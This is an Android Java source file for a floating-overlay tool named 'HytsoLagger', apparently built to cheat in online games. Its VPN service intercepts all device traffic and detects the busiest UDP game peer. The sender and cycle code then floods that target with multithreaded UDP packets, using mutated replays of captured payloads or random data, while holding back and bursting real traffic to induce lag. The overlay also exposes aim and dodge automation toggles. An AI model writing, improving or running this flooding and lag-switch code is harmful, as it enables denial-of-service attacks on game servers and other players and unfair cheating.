package com.venice.lagger;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.net.VpnService;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.PrintWriter;
import java.io.StringWriter;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketAddress;
import java.util.ArrayDeque;
import java.util.Arrays;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;

public class OverlayService extends VpnService {
    private final Handler main = new Handler(Looper.getMainLooper());
    private final Object wlock = new Object();
    private final Object qlock = new Object();
    private final Map<String, DatagramSocket> socks = new ConcurrentHashMap<>();
    private final Map<String, Flow> flows = new ConcurrentHashMap<>();
    private final Map<String, Integer> hits = new ConcurrentHashMap<>();
    private final Map<String, Peer> peers = new ConcurrentHashMap<>();
    private final ArrayDeque<Object[]> queue = new ArrayDeque<>();
    private WindowManager wm;
    private LinearLayout box;
    private LinearLayout panel;
    private TextView fab;
    private TextView info;
    private TextView lagBtn;
    private TextView blocBtn;
    private TextView aimBtn;
    private TextView dodgeBtn;
    private TextView cross;
    private WindowManager.LayoutParams crossLp;
    private WindowManager.LayoutParams lp;
    private ParcelFileDescriptor tun;
    private FileOutputStream tout;
    private volatile boolean running = false;
    private volatile boolean up = false;
    private volatile boolean hold = false;
    private volatile boolean blasting = false;
    private volatile boolean manual = false;
    private volatile int mode = 0;
    private volatile InetSocketAddress tgt;
    private volatile String targetKey = null;
    private volatile Peer cur = null;
    private volatile byte[] sample = null;
    private volatile long lastStop = 0;
    private volatile long started = 0;
    private volatile long uPkts = 0;
    private volatile long rPkts = 0;
    private volatile long dropped = 0;
    private volatile long lastReply = 0;
    private static final String[] NAMES = {"SOFT", "MED", "HARD"};
    private static final int[] PER = {40, 80, 120};
    private static final int[] BLOCK = {4000, 6000, 8000};
    private static final int[] OPEN = {400, 400, 500};
    private static final int[] MAXSZ = {300, 500, 600};
    private static final int[] THREADS = {4, 8, 12};

    static class Flow {
        Socket s;
        long seq;
        long ack;
    }

    static class Peer {
        String ip;
        int port;
        Peer(String i, int p) { ip = i; port = p; }
    }

    private boolean auto() { return mode == 0; }

    private int level() {
        if (mode == 0) return 2;
        return mode - 1;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    @Override public int onStartCommand(Intent i, int f, int s) {
        Thread.setDefaultUncaughtExceptionHandler((th, e) -> {
            try { getSharedPreferences("crash", 0).edit().putString("last", trace(e)).commit(); } catch (Throwable x) { }
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(10);
        });
        try {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel("lag", "HytsoLagger", NotificationManager.IMPORTANCE_LOW));
            Notification n = new Notification.Builder(this, "lag")
                    .setContentTitle("HytsoLagger")
                    .setContentText("Taglio totale lungo")
                    .setSmallIcon(android.R.drawable.sym_def_app_icon)
                    .build();
            try { startForeground(1, n); } catch (Exception e) { }
        } catch (Throwable t) { }
        try { show(); } catch (Throwable t) { }
        try { startTun(); } catch (Throwable t) { }
        return START_STICKY;
    }

    @Override public void onDestroy() {
        running = false;
        up = false;
        hold = false;
        blasting = false;
        try { if (tout != null) tout.close(); } catch (Exception e) { }
        try { if (tun != null) tun.close(); } catch (Exception e) { }
        try { if (cross != null && cross.getParent() != null) wm.removeView(cross); } catch (Exception e) { }
        try { if (wm != null && box != null && box.getParent() != null) wm.removeView(box); } catch (Exception e) { }
        super.onDestroy();
    }

    private static String trace(Throwable t) {
        StringWriter sw = new StringWriter();
        t.printStackTrace(new PrintWriter(sw));
        return sw.toString();
    }

    private void startTun() {
        if (up) return;
        try {
            Builder b = new Builder();
            b.setSession("HytsoLagger");
            b.addAddress("10.8.0.2", 32);
            b.addRoute("0.0.0.0", 0);
            b.addDnsServer("1.1.1.1");
            b.addDnsServer("8.8.8.8");
            b.setMtu(1500);
            b.setBlocking(true);
            b.addDisallowedApplication(getPackageName());
            tun = b.establish();
            if (tun == null) { info("VPN KO"); return; }
            FileInputStream in = new FileInputStream(tun.getFileDescriptor());
            tout = new FileOutputStream(tun.getFileDescriptor());
            up = true;
            new Thread(() -> loop(in)).start();
            new Thread(() -> {
                while (up) {
                    try { Thread.sleep(1000); } catch (Exception e) { break; }
                    for (Map.Entry<String, Integer> e : hits.entrySet()) {
                        Integer c = e.getValue();
                        if (c == null) continue;
                        int v = c / 2;
                        if (v < 2) hits.remove(e.getKey());
                        else e.setValue(v);
                    }
                }
            }).start();
            new Thread(() -> {
                while (up) {
                    try { Thread.sleep(250); } catch (Exception e) { break; }
                    ui();
                }
            }).start();
            new Thread(this::watch).start();
        } catch (Throwable t) { info("VPN KO"); }
    }

    private int cnt(String key) {
        if (key == null) return 0;
        Integer v = hits.get(key);
        if (v == null) return 0;
        return v;
    }

    private void startFlood(String key) {
        if (running) return;
        InetSocketAddress a = parse(key);
        if (a == null) return;
        tgt = a;
        targetKey = key;
        cur = peers.get(key);
        sample = null;
        running = true;
        started = System.currentTimeMillis();
        lastReply = started;
        ui();
        new Thread(this::flood).start();
    }

    private void fire(String key) {
        if (!auto() || manual) return;
        if (System.currentTimeMillis() - lastStop < 800L) return;
        startFlood(key);
    }

    private void toggleBlocco() {
        manual = !manual;
        if (manual) {
            String t = best();
            if (t != null) startFlood(t);
            if (!running) {
                running = true;
                started = System.currentTimeMillis();
                new Thread(this::flood).start();
            }
        } else {
            hold = false;
            flush();
            running = false;
            blasting = false;
        }
        ui();
    }

    private void watch() {
        int lo = 0;
        while (up) {
            try { Thread.sleep(60); } catch (Exception e) { break; }
            long now = System.currentTimeMillis();
            if (manual) {
                lo = 0;
                continue;
            }
            if (!running) {
                if (auto()) {
                    String t = best();
                    if (cnt(t) >= 4) fire(t);
                }
                continue;
            }
            if (!auto()) {
                lo = 0;
                running = false;
                hold = false;
                blasting = false;
                flush();
                ui();
                continue;
            }
            if (cnt(best()) < 2) lo++;
            else lo = 0;
            boolean minDone = now - started > 5000L;
            if ((minDone && lo >= 200) || now - started > 420000L) {
                lo = 0;
                running = false;
                hold = false;
                blasting = false;
                lastStop = now;
                flush();
                ui();
            }
        }
    }

    private void loop(FileInputStream in) {
        byte[] buf = new byte[32767];
        while (up) {
            int len;
            try { len = in.read(buf); } catch (Exception e) { break; }
            if (len < 28) continue;
            if (((buf[0] >> 4) & 0xF) != 4) continue;
            int ihl = (buf[0] & 0xF) * 4;
            int proto = buf[9];
            uPkts++;
            try {
                if (proto == 17) udp(buf, len, ihl);
                else if (proto == 6) tcp(buf, len, ihl);
            } catch (Throwable t) { }
        }
    }

    private void udp(byte[] b, int len, int ihl) {
        if (len < ihl + 8) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - 8;
        if (pl <= 0) return;
        String key = dip + ":" + dp;
        if (dp >= 1024 && dp != 1900 && dp != 5353 && dp != 3478 && dp != 3479 && dp != 3480 && dp != 3481) {
            if (!hits.containsKey(key)) {
                peers.put(key, new Peer(sip, sp));
                fire(key);
            }
            hits.merge(key, 1, Integer::sum);
            if (pl > 12 && pl <= 200 && key.equals(targetKey)) {
                sample = Arrays.copyOfRange(b, ihl + 8, len);
            }
        }
        byte[] data = Arrays.copyOfRange(b, ihl + 8, len);
        if (hold) {
            synchronized (qlock) {
                if (queue.size() >= 1500) queue.poll();
                queue.offer(new Object[]{sip, sp, dip, dp, data});
            }
            return;
        }
        DatagramSocket ds = sock(key);
        if (ds == null) return;
        try {
            ds.send(new DatagramPacket(data, data.length, InetAddress.getByName(dip), dp));
        } catch (Exception e) { }
    }

    private DatagramSocket sock(String key) {
        DatagramSocket ds = socks.get(key);
        if (ds != null) return ds;
        try {
            DatagramSocket n = new DatagramSocket();
            protect(n);
            socks.put(key, n);
            int i = key.lastIndexOf(':');
            final String dip = key.substring(0, i);
            final int dp = Integer.parseInt(key.substring(i + 1));
            final DatagramSocket fs = n;
            new Thread(() -> reader(fs, dip, dp)).start();
            return n;
        } catch (Exception e) {
            return null;
        }
    }

    private void reader(DatagramSocket ds, String dip, int dp) {
        byte[] r = new byte[32767];
        DatagramPacket p = new DatagramPacket(r, r.length);
        while (up) {
            try { ds.receive(p); } catch (Exception e) { return; }
            rPkts++;
            lastReply = System.currentTimeMillis();
            if (hold) {
                dropped++;
                continue;
            }
            Peer c = cur;
            if (c == null) continue;
            try {
                udpReply(p.getAddress().getHostAddress(), p.getPort(), c.ip, c.port, Arrays.copyOf(r, p.getLength()));
            } catch (Throwable t) { }
        }
    }

    private void back(DatagramSocket ds) {
        byte[] r = new byte[2048];
        DatagramPacket p = new DatagramPacket(r, r.length);
        while (running) {
            try { ds.receive(p); } catch (Exception e) { return; }
            rPkts++;
            lastReply = System.currentTimeMillis();
            if (hold) {
                dropped++;
                continue;
            }
            Peer c = cur;
            if (c == null) continue;
            try {
                udpReply(p.getAddress().getHostAddress(), p.getPort(), c.ip, c.port, Arrays.copyOf(r, p.getLength()));
            } catch (Throwable t) { }
        }
    }

    private void udpReply(String sip, int sp, String dip, int dp, byte[] data) {
        byte[] pkt = new byte[28 + data.length];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 17;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        pkt[20] = (byte) ((sp >> 8) & 0xFF);
        pkt[21] = (byte) (sp & 0xFF);
        pkt[22] = (byte) ((dp >> 8) & 0xFF);
        pkt[23] = (byte) (dp & 0xFF);
        int ul = 8 + data.length;
        pkt[24] = (byte) ((ul >> 8) & 0xFF);
        pkt[25] = (byte) (ul & 0xFF);
        System.arraycopy(data, 0, pkt, 28, data.length);
        int uc = csumPseudo(pkt, 20, ul, sip, dip, 17);
        pkt[26] = (byte) ((uc >> 8) & 0xFF);
        pkt[27] = (byte) (uc & 0xFF);
        write(pkt);
    }

    private void tcp(byte[] b, int len, int ihl) {
        if (len < ihl + 20) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        long cseq = u32(b, ihl + 4);
        int flags = b[ihl + 13] & 0xFF;
        int thl = ((b[ihl + 12] & 0xF0) >> 4) * 4;
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - thl;
        String key = sip + ":" + sp + ">" + dip + ":" + dp;
        Flow f = flows.get(key);

        if ((flags & 0x02) != 0 && f == null) {
            final Flow nf = new Flow();
            nf.seq = 100000L + (long) (Math.random() * 900000000L);
            nf.ack = cseq + 1;
            flows.put(key, nf);
            final String a = sip;
            final String c = dip;
            final int p1 = sp;
            final int p2 = dp;
            new Thread(() -> {
                try {
                    Socket s = new Socket();
                    protect(s);
                    s.connect(new InetSocketAddress(c, p2), 6000);
                    nf.s = s;
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x12, null);
                    nf.seq++;
                    byte[] r = new byte[16384];
                    InputStream is = s.getInputStream();
                    int n;
                    while ((n = is.read(r)) > 0) {
                        writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x18, Arrays.copyOf(r, n));
                        nf.seq += n;
                    }
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x11, null);
                } catch (Exception e) {
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x14, null);
                }
            }).start();
            return;
        }
        if (f == null) return;
        if (pl > 0 && f.s != null) {
            try { f.s.getOutputStream().write(b, ihl + thl, pl); } catch (Exception e) { }
            f.ack = cseq + pl;
            writeTcp(dip, dp, sip, sp, f.seq, f.ack, 0x10, null);
        }
        if ((flags & 0x01) != 0 && f.s != null) {
            try { f.s.close(); } catch (Exception e) { }
            flows.remove(key);
        }
    }

    private void writeTcp(String sip, int sp, String dip, int dp, long seq, long ack, int flags, byte[] data) {
        int dl = data == null ? 0 : data.length;
        byte[] pkt = new byte[40 + dl];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 6;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        int t = 20;
        pkt[t] = (byte) ((sp >> 8) & 0xFF);
        pkt[t + 1] = (byte) (sp & 0xFF);
        pkt[t + 2] = (byte) ((dp >> 8) & 0xFF);
        pkt[t + 3] = (byte) (dp & 0xFF);
        putU32(pkt, t + 4, seq);
        putU32(pkt, t + 8, ack);
        pkt[t + 12] = (byte) 0x50;
        pkt[t + 13] = (byte) flags;
        pkt[t + 14] = (byte) 0xFF;
        pkt[t + 15] = (byte) 0xFF;
        if (dl > 0) System.arraycopy(data, 0, pkt, 40, dl);
        int tc = csumPseudo(pkt, 20, 20 + dl, sip, dip, 6);
        pkt[t + 16] = (byte) ((tc >> 8) & 0xFF);
        pkt[t + 17] = (byte) (tc & 0xFF);
        write(pkt);
    }

    private void write(byte[] pkt) {
        try {
            synchronized (wlock) { tout.write(pkt); }
        } catch (Exception e) { }
    }

    private void flush() {
        int n = 0;
        while (n < 1600) {
            n++;
            Object[] e;
            synchronized (qlock) { e = queue.poll(); }
            if (e == null) break;
            String dip = (String) e[2];
            int dp = ((Integer) e[3]).intValue();
            byte[] data = (byte[]) e[4];
            DatagramSocket ds = socks.get(dip + ":" + dp);
            if (ds == null) continue;
            try {
                ds.send(new DatagramPacket(data, data.length, InetAddress.getByName(dip), dp));
            } catch (Exception x) { }
        }
        synchronized (qlock) { queue.clear(); }
    }

    private void flood() {
        final int th = THREADS[level()];
        Thread[] ts = new Thread[th];
        for (int i = 0; i < th; i++) {
            ts[i] = new Thread(this::sender);
            ts[i].start();
        }
        new Thread(this::cycle).start();
        while (running) {
            try { Thread.sleep(150); } catch (Exception e) { break; }
            String t = best();
            if (t == null) continue;
            if (!t.equals(targetKey)) {
                InetSocketAddress na = parse(t);
                if (na != null) {
                    tgt = na;
                    targetKey = t;
                    cur = peers.get(t);
                    sample = null;
                    ui();
                }
            }
        }
        blasting = false;
        hold = false;
        for (int i = 0; i < ts.length; i++) {
            try { ts[i].join(600); } catch (Exception e) { }
        }
        running = false;
        ui();
    }

    private void cycle() {
        int lv = level();
        while (running) {
            hold = true;
            blasting = true;
            if (manual) {
                sleep(200);
                continue;
            }
            sleep(BLOCK[lv]);
            blasting = false;
            hold = false;
            flush();
            sleep(OPEN[lv]);
        }
        hold = false;
        blasting = false;
    }

    private void sleep(long ms) {
        try { Thread.sleep(ms); } catch (Exception e) { }
    }

    private InetSocketAddress parse(String key) {
        try {
            int i = key.lastIndexOf(':');
            String h = key.substring(0, i);
            int p = Integer.parseInt(key.substring(i + 1));
            return new InetSocketAddress(InetAddress.getByName(h), p);
        } catch (Exception e) {
            return null;
        }
    }

    private void sender() {
        Random rnd = new Random();
        byte[] buf = new byte[2048];
        int lv = level();
        int max = MAXSZ[lv];
        int per = PER[lv];
        while (running) {
            DatagramSocket ds = null;
            try {
                ds = new DatagramSocket((SocketAddress) null);
                ds.setReuseAddress(true);
                protect(ds);
                Peer p = cur;
                boolean bound = false;
                if (p != null) {
                    try {
                        ds.bind(new InetSocketAddress(p.port));
                        bound = true;
                    } catch (Exception e) { }
                }
                if (!bound) {
                    try { ds.bind(new InetSocketAddress(0)); } catch (Exception e) { }
                }
                ds.setSendBufferSize(1 << 22);
                final DatagramSocket fds = ds;
                new Thread(() -> back(fds)).start();
                int err = 0;
                while (running) {
                    if (!blasting) {
                        try { Thread.sleep(20); } catch (Exception e) { }
                        continue;
                    }
                    InetSocketAddress a = tgt;
                    if (a == null) {
                        try { Thread.sleep(20); } catch (Exception e) { }
                        continue;
                    }
                    InetAddress addr = a.getAddress();
                    int dport = a.getPort();
                    byte[] sm = sample;
                    for (int i = 0; i < per; i++) {
                        int sz;
                        int port = 9339;
                        if (i % 3 != 0) port = dport;
                        if (sm != null) {
                            sz = sm.length;
                            System.arraycopy(sm, 0, buf, 0, sz);
                            if (sz > 10) buf[sz - 1 - rnd.nextInt(6)] = (byte) rnd.nextInt(256);
                        } else {
                            if (rnd.nextInt(100) < 80) sz = 60 + rnd.nextInt(200);
                            else sz = 260 + rnd.nextInt(Math.max(1, max - 260));
                        }
                        try {
                            ds.send(new DatagramPacket(buf, sz, addr, port));
                            err = 0;
                        } catch (Exception e) {
                            err++;
                        }
                        if (err > 400) break;
                    }
                    if (err > 400) break;
                    try { Thread.sleep(1); } catch (Exception e) { }
                }
            } catch (Exception e) {
                sleep(80);
            } finally {
                if (ds != null) {
                    try { ds.close(); } catch (Exception e) { }
                }
            }
        }
    }

    private String best() {
        String b = null;
        int m = 1;
        for (Map.Entry<String, Integer> e : hits.entrySet()) {
            Integer v = e.getValue();
            if (v == null) continue;
            if (v > m) {
                m = v;
                b = e.getKey();
            }
        }
        return b;
    }

    private GradientDrawable round(String color) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(Color.parseColor(color));
        g.setCornerRadius(16f);
        return g;
    }

    private TextView btn(String label) {
        TextView v = new TextView(this);
        v.setText(label);
        v.setTextColor(Color.WHITE);
        v.setTextSize(13f);
        v.setGravity(Gravity.CENTER);
        v.setPadding(14, 8, 14, 8);
        v.setBackground(round("#424242"));
        return v;
    }

    private void calibra() {
        if (cross != null) {
            try { wm.removeView(cross); } catch (Exception e) { }
            cross = null;
        }
        final SharedPreferences p = getSharedPreferences("cal", 0);
        cross = new TextView(this);
        cross.setText("+");
        cross.setTextColor(Color.RED);
        cross.setTextSize(30f);
        cross.setGravity(Gravity.CENTER);
        cross.setBackground(round("#66000000"));
        crossLp = new WindowManager.LayoutParams(120, 120,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        crossLp.gravity = Gravity.TOP | Gravity.START;
        int sx = (int) p.getFloat("ax", 0f);
        int sy = (int) p.getFloat("ay", 0f);
        if (sx <= 0) sx = 900;
        if (sy <= 0) sy = 500;
        crossLp.x = sx - 60;
        crossLp.y = sy - 60;
        cross.setOnTouchListener(new View.OnTouchListener() {
            float dx;
            float dy;
            @Override public boolean onTouch(View v, MotionEvent e) {
                int act = e.getActionMasked();
                if (act == MotionEvent.ACTION_DOWN) {
                    dx = crossLp.x - e.getRawX();
                    dy = crossLp.y - e.getRawY();
                    return true;
                }
                if (act == MotionEvent.ACTION_MOVE) {
                    crossLp.x = (int) (e.getRawX() + dx);
                    crossLp.y = (int) (e.getRawY() + dy);
                    try { wm.updateViewLayout(cross, crossLp); } catch (Exception ex) { }
                    return true;
                }
                if (act == MotionEvent.ACTION_UP) {
                    p.edit().putFloat("ax", crossLp.x + 60f).putFloat("ay", crossLp.y + 60f).commit();
                    try { wm.removeView(cross); } catch (Exception ex) { }
                    cross = null;
                    info("Attacco calibrato");
                    return true;
                }
                return false;
            }
        });
        wm.addView(cross, crossLp);
        info("Trascina il + sul pulsante ATTACCO e rilascia");
    }

    private void show() {
        if (!Settings.canDrawOverlays(this)) return;
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        panel = new LinearLayout(this);
        panel.setOrientation(LinearLayout.VERTICAL);
        panel.setBackground(round("#DD000000"));
        panel.setPadding(10, 10, 10, 10);
        panel.setVisibility(View.GONE);

        lagBtn = btn("LAG: AUTO");
        lagBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                mode = (mode + 1) % 4;
                ui();
            }
        });
        panel.addView(lagBtn);

        blocBtn = btn("BLOCCO: OFF");
        blocBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                toggleBlocco();
            }
        });
        panel.addView(blocBtn);

        aimBtn = btn("AIM: OFF");
        aimBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                if (AutoService.inst == null) { info("Attiva accessibilita"); return; }
                AutoService.inst.aim = !AutoService.inst.aim;
                ui();
            }
        });
        panel.addView(aimBtn);

        dodgeBtn = btn("DODGE: OFF");
        dodgeBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                if (AutoService.inst == null) { info("Attiva accessibilita"); return; }
                AutoService.inst.dodge = !AutoService.inst.dodge;
                ui();
            }
        });
        panel.addView(dodgeBtn);

        TextView calBtn = btn("CALIBRA ATTACCO");
        calBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                calibra();
            }
        });
        panel.addView(calBtn);

        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(230, LinearLayout.LayoutParams.WRAP_CONTENT);
        plp.bottomMargin = 10;
        box.addView(panel, plp);

        fab = new TextView(this);
        fab.setTextColor(Color.WHITE);
        fab.setTextSize(16f);
        fab.setGravity(Gravity.CENTER);
        fab.setBackground(round("#8E24AA"));
        box.addView(fab, new LinearLayout.LayoutParams(150, 150));

        info = new TextView(this);
        info.setTextColor(Color.WHITE);
        info.setTextSize(11f);
        info.setGravity(Gravity.CENTER);
        info.setBackground(round("#CC000000"));
        info.setPadding(10, 4, 10, 4);
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ilp.topMargin = 8;
        box.addView(info, ilp);

        lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 30;
        lp.y = 250;

        fab.setOnTouchListener(new View.OnTouchListener() {
            float dx;
            float dy;
            int sx;
            int sy;
            boolean moved;

            @Override public boolean onTouch(View v, MotionEvent e) {
                int act = e.getActionMasked();
                if (act == MotionEvent.ACTION_DOWN) {
                    dx = lp.x - e.getRawX();
                    dy = lp.y - e.getRawY();
                    sx = (int) e.getRawX();
                    sy = (int) e.getRawY();
                    moved = false;
                    return true;
                }
                if (act == MotionEvent.ACTION_MOVE) {
                    if (Math.abs(e.getRawX() - sx) > 20 || Math.abs(e.getRawY() - sy) > 20) moved = true;
                    if (moved) {
                        lp.x = (int) (e.getRawX() + dx);
                        lp.y = (int) (e.getRawY() + dy);
                        try { wm.updateViewLayout(box, lp); } catch (Exception ex) { }
                    }
                    return true;
                }
                if (act == MotionEvent.ACTION_UP) {
                    if (!moved) {
                        if (panel.getVisibility() == View.VISIBLE) panel.setVisibility(View.GONE);
                        else panel.setVisibility(View.VISIBLE);
                    }
                    return true;
                }
                return false;
            }
        });

        wm.addView(box, lp);
        ui();
    }

    private void ui() {
        main.post(() -> {
            try {
                if (fab == null || info == null) return;
                String label;
                String color;
                if (manual) {
                    label = "BLOCCO";
                    color = "#C62828";
                } else if (!auto()) {
                    label = NAMES[level()];
                    color = "#616161";
                } else if (running && hold) {
                    label = "LAG";
                    color = "#C62828";
                } else if (running) {
                    label = "APERTO";
                    color = "#2E7D32";
                } else {
                    label = "AUTO";
                    color = "#8E24AA";
                }
                fab.setText(label);
                fab.setBackground(round(color));
                if (manual) {
                    blocBtn.setText("BLOCCO: ON");
                    blocBtn.setBackground(round("#C62828"));
                } else {
                    blocBtn.setText("BLOCCO: OFF");
                    blocBtn.setBackground(round("#424242"));
                }
                if (mode == 0) {
                    lagBtn.setText("LAG: AUTO");
                    lagBtn.setBackground(round("#2E7D32"));
                } else {
                    lagBtn.setText("LAG: " + NAMES[level()]);
                    lagBtn.setBackground(round("#1565C0"));
                }
                boolean a = AutoService.inst != null && AutoService.inst.aim;
                boolean d = AutoService.inst != null && AutoService.inst.dodge;
                if (a) {
                    aimBtn.setText("AIM: ON");
                    aimBtn.setBackground(round("#2E7D32"));
                } else {
                    aimBtn.setText("AIM: OFF");
                    aimBtn.setBackground(round("#424242"));
                }
                if (d) {
                    dodgeBtn.setText("DODGE: ON");
                    dodgeBtn.setBackground(round("#2E7D32"));
                } else {
                    dodgeBtn.setText("DODGE: OFF");
                    dodgeBtn.setBackground(round("#424242"));
                }
                String t = targetKey;
                String tp = "attesa partita";
                if (t != null) tp = t;
                info.setText(NAMES[level()] + " · " + tp + "\nU" + uPkts + " R" + rPkts + " D" + dropped);
            } catch (Throwable t) { }
        });
    }

    private void info(String s) {
        main.post(() -> {
            try {
                if (info != null) info.setText(s);
            } catch (Throwable t) { }
        });
    }

    private static int u16(byte[] b, int o) {
        return ((b[o] & 0xFF) << 8) | (b[o + 1] & 0xFF);
    }

    private static long u32(byte[] b, int o) {
        long v = (long) (b[o] & 0xFF) << 24;
        v |= (long) (b[o + 1] & 0xFF) << 16;
        v |= (long) (b[o + 2] & 0xFF) << 8;
        v |= (long) (b[o + 3] & 0xFF);
        return v;
    }

    private static void putU32(byte[] b, int o, long v) {
        b[o] = (byte) (v >> 24);
        b[o + 1] = (byte) (v >> 16);
        b[o + 2] = (byte) (v >> 8);
        b[o + 3] = (byte) v;
    }

    private static String ip4(byte[] b, int o) {
        return (b[o] & 0xFF) + "." + (b[o + 1] & 0xFF) + "." + (b[o + 2] & 0xFF) + "." + (b[o + 3] & 0xFF);
    }

    private static void putIp(byte[] b, int o, String s) {
        String[] p = s.split("\\.");
        for (int i = 0; i < 4; i++) {
            b[o + i] = (byte) Integer.parseInt(p[i]);
        }
    }

    private static int csum(byte[] b, int len) {
        long sum = 0;
        for (int i = 0; i < len; i += 2) {
            int hi = b[i] & 0xFF;
            int lo = 0;
            if (i + 1 < len) lo = b[i + 1] & 0xFF;
            sum += (hi << 8) | lo;
        }
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private static int csumPseudo(byte[] pkt, int off, int len, String sip, String dip, int proto) {
        long sum = 0;
        for (int i = 12; i < 20; i += 2) sum += u16(pkt, i);
        sum += proto;
        sum += len;
        for (int i = off; i < off + len; i += 2) {
            int hi = pkt[i] & 0xFF;
            int lo = 0;
            if (i + 1 < off + len) lo = pkt[i + 1] & 0xFF;
            sum += (hi << 8) | lo;
        }
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }
}
